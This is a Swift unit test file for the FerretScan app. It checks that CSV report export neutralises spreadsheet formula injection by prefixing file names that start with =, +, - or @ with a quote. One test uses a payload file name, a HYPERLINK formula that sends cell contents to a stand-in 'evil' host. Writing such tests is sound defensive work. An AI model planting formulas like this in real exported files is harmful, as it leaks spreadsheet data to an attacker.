// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

import XCTest
@testable import FerretScan

/// Guards CSV export against spreadsheet formula injection (CWE-1236): a scanned
/// file name reaches the report verbatim, so a file literally named
/// `=HYPERLINK(...)` must be neutralized (prefixed with a single quote) rather
/// than emitted as a live formula. Parity with Android's
/// ReportBuilderTest.csvNeutralizesFormulaInjection.
final class ReportGeneratorTests: XCTestCase {

    private func finding() -> Finding {
        Finding(type: "SECRET", validator: "secrets", confidence: .high,
                confidenceScore: 95, line: 3, masked: "••••••",
                matchText: "", rationale: "", verdict: "uncertain", ordinal: 0)
    }

    private func csvContents(fileName: String) throws -> String {
        let file = FileFindings(path: "/tmp/\(fileName)", name: fileName,
                                incomplete: false, error: "", findings: [finding()])
        let url = ReportGenerator.generateCSV(folderName: "Test",
                                              findingsByPath: ["/tmp/\(fileName)": file])
        defer { try? FileManager.default.removeItem(at: url) }
        return try String(contentsOf: url, encoding: .utf8)
    }

    /// Reports go into their own directory, so hardening them never touches the
    /// temp directory the rest of the app shares.
    func testReportIsWrittenToTheDedicatedDirectory() throws {
        let url = ReportGenerator.generateCSV(folderName: "Test", findingsByPath: [:])
        defer { try? FileManager.default.removeItem(at: url) }
        XCTAssertEqual(url.deletingLastPathComponent().standardizedFileURL,
                       ReportGenerator.reportsDirectory().standardizedFileURL)
        XCTAssertNotEqual(url.deletingLastPathComponent().standardizedFileURL,
                          FileManager.default.temporaryDirectory.standardizedFileURL)
        XCTAssertTrue(FileManager.default.fileExists(atPath: url.path))
    }

    func testCSVNeutralizesFormulaInjectionInFileName() throws {
        let payload = "=HYPERLINK(\"http://evil/?x\"&A1,\"open\")"
        let csv = try csvContents(fileName: payload)
        // The cell must be quoted and prefixed with ' so no leading =/+/-/@ can
        // start a formula. The raw "=HYPERLINK cell must NOT appear unguarded.
        XCTAssertTrue(csv.contains("\"'=HYPERLINK"),
                      "formula-triggering file name must be prefixed with a quote; got:\n\(csv)")
        XCTAssertFalse(csv.contains("\"=HYPERLINK"),
                       "a cell must never begin with a bare =; got:\n\(csv)")
    }

    func testCSVGuardsAllFormulaTriggerCharacters() throws {
        for trigger in ["=", "+", "-", "@"] {
            let csv = try csvContents(fileName: "\(trigger)cmd")
            XCTAssertTrue(csv.contains("\"'\(trigger)cmd\""),
                          "file name starting with \(trigger) must be neutralized; got:\n\(csv)")
        }
    }

    func testCSVLeavesOrdinaryFileNameUnprefixed() throws {
        let csv = try csvContents(fileName: "report.txt")
        XCTAssertTrue(csv.contains("\"report.txt\""), "ordinary names must not be altered")
        XCTAssertFalse(csv.contains("'report.txt"), "ordinary names must not get a quote prefix")
    }
}
